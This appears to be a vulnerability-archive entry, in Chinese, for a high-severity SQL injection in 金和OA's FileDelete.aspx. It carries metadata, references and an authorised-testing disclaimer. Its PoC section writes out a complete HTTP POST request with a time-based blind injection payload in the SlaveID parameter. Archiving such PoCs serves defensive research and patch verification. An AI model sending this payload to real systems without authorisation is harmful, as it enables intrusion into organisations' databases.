---
title: 金和OA FileDelete.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 金和
product: 金和OA
published: '2025-09-04'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10141.html
biupoc_url: https://poc.biu.life/ti/TEXLwXKYBZVebyL1waSYrsvcIAySLH9oT15YprBUEN3SQ_enB2YDWfuwp8zGMu2KxoFn-g7274XRN4OsyKd6RNE
references:
- https://mrxn.net/jswz/jhsoft-accept-FileDelete-sqli.html
- https://www.ddpoc.com/DVB-2025-10141.html
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/7
- https://zhousa.com/archives/90731.html
---

# 金和OA FileDelete.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TEXLwXKYBZVebyL1waSYrsvcIAySLH9oT15YprBUEN3SQ_enB2YDWfuwp8zGMu2KxoFn-g7274XRN4OsyKd6RNE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：金和OA
- **收录日期**：2025-09-04
- **PoC 状态**：Public

## 描述

金和OA FileDelete.aspx 存在SQL注入漏洞，攻击者可构造恶意请求获取数据库敏感信息。

## PoC

```http
POST /c6/Jhsoft.Web.accept/FileDelete.aspx/ HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

SlaveID=1')WAITFOR/**/DELAY'0:0:5'--/Temp/
```

独立文件：[`pocs/2025/2025_金和oa-filedelete-aspx-sql注入漏洞.http`](../../pocs/2025/2025_金和oa-filedelete-aspx-sql注入漏洞.http)


## 参考链接

- https://mrxn.net/jswz/jhsoft-accept-FileDelete-sqli.html
- https://www.ddpoc.com/DVB-2025-10141.html
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/7
- https://zhousa.com/archives/90731.html
